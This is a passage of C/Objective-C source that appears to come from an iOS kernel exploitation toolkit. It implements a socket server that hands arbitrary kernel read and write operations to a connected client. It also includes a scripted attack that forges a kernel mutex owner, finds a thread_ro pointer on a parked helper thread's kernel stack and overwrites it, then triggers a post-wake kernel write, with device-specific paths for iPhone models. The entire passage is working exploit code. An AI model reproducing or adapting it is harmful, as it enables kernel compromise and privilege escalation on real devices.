    RCDuoWorkerTROResultFrame frame = {
        .magic = kDuoWorkerTROResultMagic,
        .sequence = sequence,
        .status = status,
        .result = *result,
    };
    BOOL sent = RCIOTransferTimedNonblocking(
        client, &frame, sizeof(frame), YES, 5000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_result_frame seq=%u status=%d phase=%u flags=0x%x sent=%d terminal=%d errno=%d\n",
        sequence, status, result->phase, result->flags, sent, terminal,
        sent ? 0 : errno);
    return sent;
}

static BOOL RCIOWorkerWaitCommandFrame(int client, uint32_t sequence,
                                       uint32_t command,
                                       uint32_t timeoutMs) {
    uint64_t started = RCIOMonotonicMilliseconds();
    RCDuoWorkerTROCommandFrame frame = {0};
    BOOL received = RCIOTransferTimedNonblocking(
        client, &frame, sizeof(frame), NO, timeoutMs);
    BOOL valid = received && frame.magic == kDuoWorkerTROCommandMagic &&
        frame.sequence == sequence && frame.command == command;
    uint64_t now = RCIOMonotonicMilliseconds();
    unsigned waitMs = started && now && now >= started ?
        (unsigned)MIN(now - started, UINT_MAX) : 0;
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_command_frame command=%u seq=%u received=%d valid=%d wait_ms=%u timeout_ms=%u errno=%d\n",
        command, sequence, received, valid, waitMs, timeoutMs,
        valid ? 0 : errno);
    return valid;
}

static int RCIOWorkerRestorePostWake(
    const RCDuoTROPostWakePlan *postWake,
    const KRWDuoRemoteCallOffsets *o) {
    (void)o;
    int finalStatus = KRWStatusOK;
    for (unsigned i = 0; i < 2; ++i) {
        int status;
        if (krw_uses_socket_carrier()) {
            uint64_t value = postWake->restoreValue[i];
            status = krw_kwritebuf(postWake->restoreAddress[i],
                                   &value, sizeof(value));
        } else {
            status = krw_kwrite64_exact_blocked(
                postWake->restoreAddress[i], postWake->restoreValue[i]);
        }
        fprintf(stderr,
            "RC DUO WORKER_IO post_wake_restore index=%u address=0x%016llx value=0x%016llx status=%d\n",
            i, postWake->restoreAddress[i], postWake->restoreValue[i],
            status);
        if (status != KRWStatusOK && finalStatus == KRWStatusOK)
            finalStatus = status;
    }
    int quiesceStatus = krw_transport_quiesce(kRCDuoWorkerScriptQuiesceTimeoutMs);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_restore_quiesce status=%d\n",
        quiesceStatus);
    if (quiesceStatus != KRWStatusOK && finalStatus == KRWStatusOK)
        finalStatus = quiesceStatus;
    return finalStatus;
}

// Upstream's generalized signature: the blocked helper stack contains the
// dummy thread_ro pointer and the Mach exception mask supplied by this
// process. Search a bounded frame area and require one matching pair. The app
// controls both values, so the result does not depend on a build-specific
// stack offset.
static BOOL RCIOWorkerFindTROStackSignature(uint64_t savedState,
                                            uint64_t kernelSP,
                                            uint64_t dummyTro,
                                            uint64_t masks,
                                            uint64_t *troSlot,
                                            uint64_t *maskSlot) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (o->arm_kernel_saved_state_sp < 0x10) return NO;
    uint64_t rawFP = 0;
    if (!RCIOWorkerRead64(savedState + o->arm_kernel_saved_state_sp - 0x10,
                          &rawFP, "saved-fp")) return NO;
    uint64_t fp = RCIOPointerForAccess(rawFP);
    for (unsigned frame = 0; frame < 16; ++frame) {
        if (!RCIOIsKernelPointer(fp) || fp <= kernelSP ||
            fp - kernelSP > 0x4000) break;
        uint64_t spill = fp - 0x48;
        uint64_t value = 0;
        if (!RCIOWorkerRead64(spill, &value, "frame-spill")) return NO;
        if (value == dummyTro) {
            uint64_t foundMask = 0;
            unsigned matches = 0;
            for (int32_t delta = -0x20; delta <= 0x20; delta += 8) {
                uint64_t address = spill + delta;
                if (address == spill) continue;
                uint64_t candidate = 0;
                if (!RCIOWorkerRead64(address, &candidate,
                                      "frame-mask")) return NO;
                if (candidate == masks) {
                    foundMask = address;
                    ++matches;
                }
            }
            if (matches != 1) return NO;
            *troSlot = spill;
            *maskSlot = foundMask;
            return YES;
        }
        uint64_t previous = 0;
        if (!RCIOWorkerRead64(fp, &previous, "previous-frame")) return NO;
        uint64_t next = RCIOPointerForAccess(previous);
        if (next <= fp) break;
        fp = next;
    }
    return NO;
}

static BOOL RCIOWorkerTROScript(
    int client, const RCDuoWorkerRequest *request) {
    RCDuoWorkerReply ack = {
        .magic = kDuoWorkerIOMagic,
        .sequence = request->sequence,
        .status = KRWStatusInvalidArgument,
    };
    if (request->length != sizeof(RCDuoTROPlan) ||
        request->address || request->value) {
        RCIOTransfer(client, &ack, sizeof(ack), YES);
        return NO;
    }
    RCDuoTROPlan plan = {0};
    if (!RCIOTransfer(client, &plan, sizeof(plan), NO)) return NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    BOOL hasPostWake = plan.postWake.triggerAddress != 0;
    BOOL postWakeValid = YES;
    if (hasPostWake) {
        postWakeValid = (plan.postWake.triggerAddress & 7) == 0 &&
            RCIOIsKernelPointer(plan.postWake.triggerAddress) &&
            plan.postWake.reserved[0] == 0 &&
            plan.postWake.reserved[1] == 0 &&
            (plan.behavior ==
                 (EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES) ||
             plan.behavior ==
                 (EXCEPTION_STATE | MACH_EXCEPTION_CODES));
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] != 0 &&
                (plan.postWake.restoreAddress[i] & 7) == 0 &&
                RCIOIsKernelPointer(plan.postWake.restoreAddress[i]);
        }
    } else {
        postWakeValid = plan.postWake.triggerValue == 0 &&
            plan.postWake.reserved[0] == 0 &&
            plan.postWake.reserved[1] == 0;
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] == 0 &&
                plan.postWake.restoreValue[i] == 0;
        }
    }
    BOOL behaviorValid =
        (plan.behavior == (EXCEPTION_STATE | MACH_EXCEPTION_CODES) ||
         plan.behavior == (EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES)) &&
        plan.flavor == ARM_THREAD_STATE64;
    BOOL valid = !plan.reserved && plan.ownerCtid > 0 &&
        plan.ownerCtid < UINT32_C(0x40000000) &&
        RCIOIsKernelPointer(plan.helperThread) &&
        RCIOIsKernelPointer(plan.dummyThread) &&
        RCIOIsKernelPointer(plan.dummyTro) &&
        RCIOIsKernelPointer(plan.targetTro) &&
        plan.dummyTro != plan.targetTro &&
        plan.dummyMutex == plan.dummyThread +
            o->thread_mutex_lck_mtx_data &&
        (plan.dummyMutex & 7) == 0 && plan.masks != 0 &&
        behaviorValid && postWakeValid;
    if (!valid) {
        fprintf(stderr, "RC DUO WORKER_IO script_plan=INVALID\n");
        RCIOTransfer(client, &ack, sizeof(ack), YES);
        return NO;
    }
    fprintf(stderr,
        "RC DUO WORKER_IO script_plan=PASS seq=%u helper=0x%016llx dummy=0x%016llx target_tro=0x%016llx mutex=0x%016llx behavior=0x%x flavor=%u post_wake=%d\n",
        request->sequence, plan.helperThread, plan.dummyThread,
        plan.targetTro, plan.dummyMutex, plan.behavior, plan.flavor,
        hasPostWake);
    int status = RCIOKmax64Blocked(
        plan.dummyMutex, plan.ownerCtid);
    fprintf(stderr,
        "RC DUO WORKER_IO script_owner status=%d mutex=0x%016llx owner=0x%x\n",
        status, plan.dummyMutex, plan.ownerCtid);
    ack.status = status;
    if (!RCIOTransfer(client, &ack, sizeof(ack), YES) ||
        status != KRWStatusOK) return NO;

    // The controller resumes the helper only after receiving the owner ACK,
    // then sends this fixed nonblocking start frame. Waiting for it removes
    // the old race where the worker sampled a zero kstack before the helper
    // had entered thread_set_exception_ports.
    if (!RCIOWorkerWaitCommandFrame(client, request->sequence,
                                    RCDuoWorkerCommandStart, 30000)) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_start=TIMEOUT seq=%u\n",
            request->sequence);
        int restoreStatus = krw_kwrite64_exact_blocked(plan.dummyMutex, 0);
        int drainStatus = krw_transport_quiesce(kRCDuoWorkerScriptQuiesceTimeoutMs);
        fprintf(stderr,
            "RC DUO WORKER_IO script_start_recovery restore=%d drain=%d\n",
            restoreStatus, drainStatus);
        return NO;
    }

    // All following kernel I/O is initiated here, with no controller request.
    usleep(100000);
    RCDuoTROResult result = {.phase = 1};
    uint64_t raw = 0, kstack = 0, savedSP = 0;
    uint64_t maskSlot = 0, retargetReadback = 0, mutexWord = 0;
    BOOL success = NO;
    BOOL readSessionOpen = NO;
    uint32_t failurePhase = 0;
    status = RCIOReadSessionBegin();
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=stack begin=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto release_mutex;
    }
    readSessionOpen = YES;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        result.phase = 2;
        if (RCIOWorkerRead64(plan.helperThread +
                o->thread_machine_kstackptr, &raw, "kstack")) {
            kstack = RCIOPointerForAccess(raw);
            if (RCIOIsKernelPointer(kstack) &&
                RCIOWorkerRead64(kstack + o->arm_kernel_saved_state_sp,
                    &savedSP, "saved-sp")) {
                result.kernelSP = RCIOPointerForAccess(savedSP);
                if (RCIOIsKernelPointer(result.kernelSP)) break;
            }
        }
        fprintf(stderr,
            "RC DUO WORKER_IO script_wait_helper attempt=%u raw=0x%016llx\n",
            attempt, raw);
        usleep(50000);
    }
    if (!RCIOIsKernelPointer(result.kernelSP)) goto release_mutex;
    result.phase = 3;
    const BOOL kernel42 = (krw_info().kernelBase >> 40) != 0xffffff;
    if (kernel42) {
        // Upstream dynamic signature. The 42-bit helper stack layout is not a
        // fixed savedSP offset; locate the controlled X27/mask pair instead.
        if (!RCIOWorkerFindTROStackSignature(
                kstack, result.kernelSP, plan.dummyTro, plan.masks,
                &result.troSlot, &maskSlot) ||
            !RCIOWorkerRead64(result.troSlot, &result.savedTro,
                              "saved-tro") ||
            !RCIOWorkerRead64(maskSlot, &result.savedMask,
                              "saved-mask") ||
            result.savedTro != plan.dummyTro ||
            result.savedMask != plan.masks) {
            fprintf(stderr,
                "RC DUO WORKER_IO script_signature=FAIL tro=0x%016llx mask=0x%016llx expected_tro=0x%016llx expected_mask=0x%016llx\n",
                result.savedTro, result.savedMask, plan.dummyTro, plan.masks);
            goto release_mutex;
        }
    } else {
        // Preserve Terminus's validated 39-bit compatibility path.
        BOOL a13Tro =
            KRWDuoRemoteCallCurrentTarget() == KRWDuoRemoteCallTarget24B156A13;
        if (a13Tro) {
            result.troSlot = RCIOWorkerA13TROSlot(
                kstack, krw_info().kernelSlide, plan.dummyTro);
            if (!result.troSlot) {
                fprintf(stderr,
                    "RC DUO WORKER_IO script_signature=FAIL a13_tro_slot_not_found kstack=0x%016llx\n",
                    kstack);
                goto release_mutex;
            }
            result.savedMask = plan.masks;
            if (!RCIOWorkerRead64(result.troSlot, &result.savedTro,
                                  "saved-tro") ||
                result.savedTro != plan.dummyTro) {
                fprintf(stderr,
                    "RC DUO WORKER_IO script_signature=FAIL a13_tro=0x%016llx mask=0x%016llx expected_tro=0x%016llx slot=0x%016llx\n",
                    result.savedTro, result.savedMask, plan.dummyTro,
                    result.troSlot);
                goto release_mutex;
            }
        } else {
            result.troSlot = result.kernelSP + kDuoWorkerTROStackSlot;
            maskSlot = result.kernelSP + kDuoWorkerTROMaskSlot;
            if (!RCIOWorkerRead64(result.troSlot, &result.savedTro,
                                  "saved-tro") ||
                !RCIOWorkerRead64(maskSlot, &result.savedMask,
                                  "saved-mask") ||
                result.savedTro != plan.dummyTro ||
                result.savedMask != plan.masks) {
                fprintf(stderr,
                    "RC DUO WORKER_IO script_signature=FAIL tro=0x%016llx mask=0x%016llx expected_tro=0x%016llx expected_mask=0x%016llx\n",
                    result.savedTro, result.savedMask, plan.dummyTro,
                    plan.masks);
                goto release_mutex;
            }
        }
    }
    fprintf(stderr,
        "RC DUO WORKER_IO script_signature=PASS sp=0x%016llx slot=0x%016llx\n",
        result.kernelSP, result.troSlot);
    status = RCIOReadSessionEnd();
    readSessionOpen = NO;
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=stack end=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto release_mutex;
    }
    result.phase = 4;
    result.flags |= RCDuoTROResultRetargetAttempted;
    status = krw_kwrite64_exact_blocked(result.troSlot, plan.targetTro);
    fprintf(stderr,
        "RC DUO WORKER_IO script_retarget status=%d slot=0x%016llx\n",
        status, result.troSlot);
    if (status != KRWStatusOK) goto release_mutex;
    result.flags |= RCDuoTROResultRetargeted;

    /* The H18 exact carrier already waits its hardware completion window.
     * Starting a new bulk-read model solely to verify this blocked stack slot
     * has repeatedly wedged after the successful store on iPhone19,4.  The
     * helper cannot consume X27 while its mutex still has our live owner; move
     * directly to Terminus's ownerless handoff.  If either exact store were not
     * to land, the later helper/guard proof fails closed without dispatching a
     * target PC. */
    result.phase = 6;
    status = krw_kwrite64_exact_blocked(
        plan.dummyMutex, UINT64_C(0x0000000040000000));
    fprintf(stderr,
        "RC DUO WORKER_IO script_handoff status=%d mutex=0x%016llx post_store_readback=skipped\n",
        status, plan.dummyMutex);
    if (status != KRWStatusOK) goto complete;
    result.flags |= RCDuoTROResultOwnerless;
    result.phase = 7;
    status = krw_transport_quiesce(kRCDuoWorkerScriptQuiesceTimeoutMs);
    fprintf(stderr,
        "RC DUO WORKER_IO script_quiesce status=%d\n", status);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    success = (result.flags & (RCDuoTROResultRetargeted |
                              RCDuoTROResultOwnerless |
                              RCDuoTROResultQuiesced)) ==
              (RCDuoTROResultRetargeted |
               RCDuoTROResultOwnerless |
               RCDuoTROResultQuiesced);
    goto complete;

    /* Recovery path for a failed stack signature or retarget store. */
release_mutex:
    // A failed stack signature still leaves the helper asleep behind the
    // forged owner. Release that lock whenever its complete parked state is
    // observed, so the controller can wake and join the owned helper.
    if (!(result.flags & RCDuoTROResultRetargeted))
        failurePhase = result.phase;
    result.phase = 5;
    if (!readSessionOpen) {
        status = RCIOReadSessionBegin();
        if (status == KRWStatusOK) {
            readSessionOpen = YES;
        } else {
            fprintf(stderr,
                "RC DUO WORKER_IO script_read_session phase=mutex begin=%d error=%s\n",
                status, krw_last_error().UTF8String ?: "unknown");
            goto complete;
        }
    }
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        if (RCIOWorkerRead64(plan.dummyMutex, &mutexWord,
                             "parked-mutex")) {
            uint32_t state = (uint32_t)mutexWord;
            uint32_t owner = state & UINT32_C(0x0fffffff);
            uint32_t flags = state & UINT32_C(0xf0000000);
            uint32_t tails = (uint32_t)(mutexWord >> 32);
            if (owner == plan.ownerCtid &&
                flags == UINT32_C(0x40000000) && tails == 0) break;
        }
        fprintf(stderr,
            "RC DUO WORKER_IO script_mutex_wait attempt=%u value=0x%016llx\n",
            attempt, mutexWord);
        usleep(20000);
    }
    if (((uint32_t)mutexWord & UINT32_C(0x0fffffff)) != plan.ownerCtid ||
        ((uint32_t)mutexWord & UINT32_C(0xf0000000)) !=
            UINT32_C(0x40000000) || (mutexWord >> 32) != 0) goto complete;
    status = RCIOReadSessionEnd();
    readSessionOpen = NO;
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=mutex end=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto complete;
    }
    result.phase = 6;
    status = krw_kwrite64_exact_blocked(
        plan.dummyMutex, UINT64_C(0x0000000040000000));
    fprintf(stderr,
        "RC DUO WORKER_IO script_handoff status=%d mutex=0x%016llx\n",
        status, plan.dummyMutex);
    if (status != KRWStatusOK) goto complete;
    status = RCIOReadSessionBegin();
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=handoff begin=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto complete;
    }
    readSessionOpen = YES;
    // The waiter may consume the ownerless handoff before this read. Both the
    // published ownerless word and the resulting unlocked zero are safe.
    if (!RCIOWorkerRead64(plan.dummyMutex, &result.mutexReadback,
                          "handoff-readback") ||
        (result.mutexReadback != UINT64_C(0x0000000040000000) &&
         result.mutexReadback != 0))
        goto complete;
    status = RCIOReadSessionEnd();
    readSessionOpen = NO;
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=handoff end=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto complete;
    }
    result.flags |= RCDuoTROResultOwnerless;
    result.phase = 7;
    status = krw_transport_quiesce(kRCDuoWorkerScriptQuiesceTimeoutMs);
    fprintf(stderr,
        "RC DUO WORKER_IO script_quiesce status=%d\n", status);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    success = (result.flags & (RCDuoTROResultRetargeted |
                              RCDuoTROResultOwnerless |
                              RCDuoTROResultQuiesced)) ==
              (RCDuoTROResultRetargeted |
               RCDuoTROResultOwnerless |
               RCDuoTROResultQuiesced);

complete:;
    if (readSessionOpen) {
        int endStatus = RCIOReadSessionEnd();
        readSessionOpen = NO;
        if (endStatus != KRWStatusOK) {
            fprintf(stderr,
                "RC DUO WORKER_IO script_read_session cleanup_end=%d error=%s\n",
                endStatus, krw_last_error().UTF8String ?: "unknown");
        }
    }
    if (!success && failurePhase) result.phase = failurePhase;
    int finalStatus = success ? KRWStatusOK : KRWStatusPrimitiveFailed;
    if (success && hasPostWake)
        result.flags |= RCDuoTROResultPostWakeArmed;
    fprintf(stderr,
        "RC DUO WORKER_IO script_result status=%d phase=%u flags=0x%x sp=0x%016llx slot=0x%016llx handoff=0x%016llx\n",
        finalStatus, result.phase, result.flags, result.kernelSP,
        result.troSlot, result.mutexReadback);
    BOOL published = RCIOWorkerSendResultFrame(
        client, request->sequence, finalStatus, &result,
        !success || !hasPostWake);
    if (!published || !success || !hasPostWake) return published;

    // The target exception action is not installed until the controller wakes
    // the parked helper. Wait for that verified helper return before issuing
    // AST_GUARD. The socket is kept nonblocking throughout this parked-helper
    // interval so a lost frame cannot strand either process in sbwait.
    if (!RCIOWorkerWaitCommandFrame(client, request->sequence,
                                    RCDuoWorkerCommandTrigger,
                                    kRCDuoWorkerScriptQuiesceTimeoutMs)) {
        result.phase = 9;
        result.flags &= ~RCDuoTROResultQuiesced;
        finalStatus = RCIOWorkerRestorePostWake(&plan.postWake, o);
        if (finalStatus == KRWStatusOK) {
            result.flags |= RCDuoTROResultRestored |
                RCDuoTROResultQuiesced;
        }
        RCIOWorkerSendResultFrame(
            client, request->sequence, KRWStatusPrimitiveFailed,
            &result, YES);
        return NO;
    }

    result.phase = 8;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = RCIOKmax64Blocked(
        plan.postWake.triggerAddress, plan.postWake.triggerValue);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_trigger address=0x%016llx value=0x%016llx status=%d\n",
        plan.postWake.triggerAddress, plan.postWake.triggerValue,
        finalStatus);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultTriggered;
        finalStatus = krw_transport_quiesce(kRCDuoWorkerScriptQuiesceTimeoutMs);
        fprintf(stderr,
            "RC DUO WORKER_IO post_wake_trigger_quiesce status=%d\n",
            finalStatus);
        if (finalStatus == KRWStatusOK)
            result.flags |= RCDuoTROResultQuiesced;
    }
    published = RCIOWorkerSendResultFrame(
        client, request->sequence, finalStatus, &result, NO);
    if (!published) return NO;

    // Whether triggering succeeded or not, accept a restoration command so
    // the controller can unwind the three temporary target words.
    BOOL restoreCommand = RCIOWorkerWaitCommandFrame(
        client, request->sequence,
        RCDuoWorkerCommandRestore, kRCDuoWorkerScriptQuiesceTimeoutMs);
    result.phase = 9;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = RCIOWorkerRestorePostWake(&plan.postWake, o);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultRestored |
            RCDuoTROResultQuiesced;
    }
    published = RCIOWorkerSendResultFrame(
        client, request->sequence,
        restoreCommand ? finalStatus : KRWStatusPrimitiveFailed,
        &result, YES);
    return published && restoreCommand && finalStatus == KRWStatusOK;
}

static _Atomic BOOL gRCDuoWorkerServerExited;

BOOL RCDuoWorkerIOServerExited(void) {
    return atomic_load(&gRCDuoWorkerServerExited);
}

static void RCIOServeConnection(int client, const uint8_t token[16],
                                KRWInfo info) {
    atomic_store(&gRCDuoWorkerServingClient, 1);
    RCIOSetSocketOptions(client);
    RCDuoWorkerHello hello = {0};
    BOOL helloRead = RCIOTransfer(client, &hello, sizeof(hello), NO);
    BOOL authenticated = helloRead &&
        hello.magic == kDuoWorkerIOMagic &&
        hello.slide == info.kernelSlide && hello.base == info.kernelBase &&
        memcmp(hello.token, token, sizeof(token)) == 0;
    RCDuoWorkerHelloReply helloReply = {
        .magic = kDuoWorkerIOMagic,
        .slide = info.kernelSlide,
        .base = info.kernelBase,
        .status = authenticated ? 0 : 1,
    };
    RCIOTransfer(client, &helloReply, sizeof(helloReply), YES);
    if (!authenticated) {
        close(client);
        atomic_store(&gRCDuoWorkerServingClient, 0);
        RCIOLifecycleLog("auth=FAIL hello_read=%d", helloRead ? 1 : 0);
        return;
    }
    RCIOLifecycleLog("auth=PASS mode=socket-frame nonblocking=1");
    uint32_t expectedSequence = 1;
    BOOL usedCarrier = NO;
    BOOL terminalScript = NO;
    BOOL bulkSessionActive = NO;
    for (;;) {
        RCDuoWorkerRequest request = {0};
        if (!RCIOTransfer(client, &request, sizeof(request), NO)) break;
        RCDuoWorkerReply reply = {
            .magic = kDuoWorkerIOMagic,
            .sequence = expectedSequence,
            .status = KRWStatusInvalidArgument,
        };
        BOOL valid = request.magic == kDuoWorkerIOMagic &&
            request.sequence == expectedSequence &&
            request.reserved == 0;
        if (!valid) {
            fprintf(stderr,
                "RC DUO WORKER_IO request_invalid seq=%u expected=%u\n",
                request.sequence, expectedSequence);
            break;
        }
        ++expectedSequence;
        if (request.operation == RCDuoWorkerOpTROScript) {
            usedCarrier = YES;
            terminalScript = YES;
            fprintf(stderr,
                "RC DUO WORKER_IO script_request seq=%u state=received\n",
                request.sequence);
            BOOL published = RCIOWorkerTROScript(client, &request);
            fprintf(stderr,
                "RC DUO WORKER_IO script_terminal published=%d\n",
                published);
            if (!published) break;
            terminalScript = NO;
            continue;
        }
        if (request.operation == RCDuoWorkerOpWrite) {
            uint8_t bytes[kDuoWorkerMaxWrite];
            BOOL payloadValid = request.length > 0 &&
                request.length <= sizeof(bytes) && request.value == 0 &&
                RCIOTransfer(client, bytes, request.length, NO);
            if (payloadValid) {
                usedCarrier = YES;
                reply.status = krw_kwritebuf(request.address, bytes,
                                             request.length);
            }
            fprintf(stderr,
                "RC DUO WORKER_IO op=%u seq=%u address=0x%016llx length=%u status=%d error=%s\n",
                request.operation, request.sequence, request.address,
                request.length, reply.status,
                reply.status == KRWStatusOK ? "none" :
                    (krw_last_error().UTF8String ?: "unknown"));
            if (!RCIOTransfer(client, &reply, sizeof(reply), YES)) break;
            continue;
        }
        uint64_t start = (uint64_t)clock();
        switch ((RCDuoWorkerOp)request.operation) {
            case RCDuoWorkerOpRead:
                if (request.length > 0 &&
                    request.length <= sizeof(reply.data) &&
                    request.value == 0) {
                    usedCarrier = YES;
                    reply.status = krw_kreadbuf(request.address, reply.data,
                                                 request.length);
                    if (reply.status == KRWStatusOK)
                        reply.length = request.length;
                }
                break;
            case RCDuoWorkerOpWrite64:
                if (request.length == 0 && (request.address & 7) == 0) {
                    usedCarrier = YES;
                    reply.status =
                        (bulkSessionActive && !krw_uses_socket_carrier()) ?
                        krw_kwrite64_observed(request.address,
                                              request.value) :
                        krw_kwrite64_exact(request.address,
                                            request.value);
                }
                break;
            case RCDuoWorkerOpMax64:
                if (request.length == 0 && (request.address & 7) == 0) {
                    usedCarrier = YES;
                    reply.status = RCIOKmax64(request.address,
                                              request.value);
                }
                break;
            case RCDuoWorkerOpQuiesce:
                if (!request.address && !request.value && !request.length)
                    reply.status = krw_transport_quiesce(kRCDuoWorkerScriptQuiesceTimeoutMs);
                break;
            case RCDuoWorkerOpReadSessionBegin:
                if (!request.address && !request.value && !request.length) {
                    reply.status = RCIOReadSessionBegin();
                    if (reply.status == KRWStatusOK)
                        bulkSessionActive = !krw_uses_socket_carrier();
                }
                break;
            case RCDuoWorkerOpReadSessionEnd:
                if (!request.address && !request.value && !request.length) {
                    reply.status = RCIOReadSessionEnd();
                    if (reply.status == KRWStatusOK)
                        bulkSessionActive = NO;
                }
                break;
            case RCDuoWorkerOpClose:
                if (!request.address && !request.value && !request.length)
                    reply.status = KRWStatusOK;
                break;
            default:
                break;
        }
        fprintf(stderr,
            "RC DUO WORKER_IO op=%u seq=%u address=0x%016llx length=%u status=%d cpu_ticks=%llu error=%s\n",
            request.operation, request.sequence, request.address,
            request.length, reply.status,
            (unsigned long long)((uint64_t)clock() - start),
            reply.status == KRWStatusOK ? "none" :
                (krw_last_error().UTF8String ?: "unknown"));
        if (!RCIOTransfer(client, &reply, sizeof(reply), YES)) break;
        if (request.operation == RCDuoWorkerOpClose) break;
    }
    // Close the socket before draining the carrier so an abandoning client
    // never waits on us and the kernel side is unblocked promptly.
    close(client);
    int sessionEnd = RCIOReadSessionEnd();
    if (sessionEnd != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO final_read_session_end=%d error=%s\n",
            sessionEnd, krw_last_error().UTF8String ?: "unknown");
    }
    int drain = KRWStatusOK;
    if (usedCarrier && !terminalScript) {
        drain = krw_transport_quiesce(kRCDuoWorkerScriptQuiesceTimeoutMs);
    }
    atomic_store(&gRCDuoWorkerServingClient, 0);
    RCIOLifecycleLog("session_closed listening=1 final_quiesce=%d", drain);
}

static int RCIOOpenListener(void) {
    int listener = socket(AF_INET, SOCK_STREAM, 0);
    if (listener < 0) return -1;
    int reuse = 1;
    setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    struct sockaddr_in address = RCIOAddress();
    if (bind(listener, (struct sockaddr *)&address, sizeof(address)) < 0 ||
        listen(listener, 1) < 0) {
        int saved = errno;
        close(listener);
        errno = saved;
        return -1;
    }
    return listener;
}

void RCDuoWorkerIOServer(void) {
    uint8_t token[16] = {0};
    if (!RCIOParseToken(token) ||
        !krw_duo_remotecall_milestone_is_supported()) {
        RCIOLifecycleLog("server_identity_or_token=FAIL");
        atomic_store(&gRCDuoWorkerServerExited, YES);
        return;
    }
    int init = krw_init(nil);
    if (init != KRWStatusOK) {
        RCIOLifecycleLog("server_init=%d", init);
        atomic_store(&gRCDuoWorkerServerExited, YES);
        return;
    }
    KRWInfo info = krw_info();
    int listener = RCIOOpenListener();
    if (listener < 0) {
        RCIOLifecycleLog("listener_errno=%d", errno);
        atomic_store(&gRCDuoWorkerServerExited, YES);
        return;
    }
    RCIOLifecycleLog("ready=1 pid=%d", getpid());
    unsigned listenerRetries = 0;
    BOOL failureLogged = NO;
    int listenerError = 0;
    for (;;) {
        if (listener < 0) {
            if (listenerRetries >= kRCDuoWorkerListenerMaxRetries) {
                RCIOLifecycleLog("server_relisten_limit=%u errno=%d",
                                 listenerRetries, listenerError);
                break;
            }
            ++listenerRetries;
            usleep(kRCDuoWorkerListenerRetryDelayUs);
            listener = RCIOOpenListener();
            if (listener < 0) listenerError = errno;
            continue;
        }
        fd_set set;
        FD_ZERO(&set);
        FD_SET(listener, &set);
        struct timeval wait = {.tv_sec = 600};
        int selected = select(listener + 1, &set, NULL, NULL, &wait);
        if (selected < 0) {
            if (errno == EINTR) continue;
            if (!failureLogged) {
                RCIOLifecycleLog("accept_wait=%d errno=%d", selected, errno);
                failureLogged = YES;
            }
            listenerError = errno;
            close(listener);
            listener = -1;
            continue;
        }
        if (selected == 0) {
            // A full idle interval proves the listener survived. Allow a later
            // suspension to report its own first failure once.
            listenerRetries = 0;
            failureLogged = NO;
            continue;
        }
        int client = accept(listener, NULL, NULL);
        if (client < 0) {
            if (errno == EINTR) continue;
            if (!failureLogged) {
                RCIOLifecycleLog("accept_errno=%d", errno);
                failureLogged = YES;
            }
            listenerError = errno;
            close(listener);
            listener = -1;
            continue;
        }
        listenerRetries = 0;
        failureLogged = NO;
        // The app can background and krw_deinit() between sessions; refresh
        // the KRW state per connection so the handshake matches the client.
        if (!krw_is_ready()) {
            int reinit = krw_init(nil);
            if (reinit != KRWStatusOK) {
                RCIOLifecycleLog("reinit=%d closing_client=1", reinit);
                close(client);
                continue;
            }
        }
        info = krw_info();
        RCIOServeConnection(client, token, info);
    }
    if (listener >= 0) close(listener);
    RCIOLifecycleLog("server_exit");
    atomic_store(&gRCDuoWorkerServerExited, YES);
}
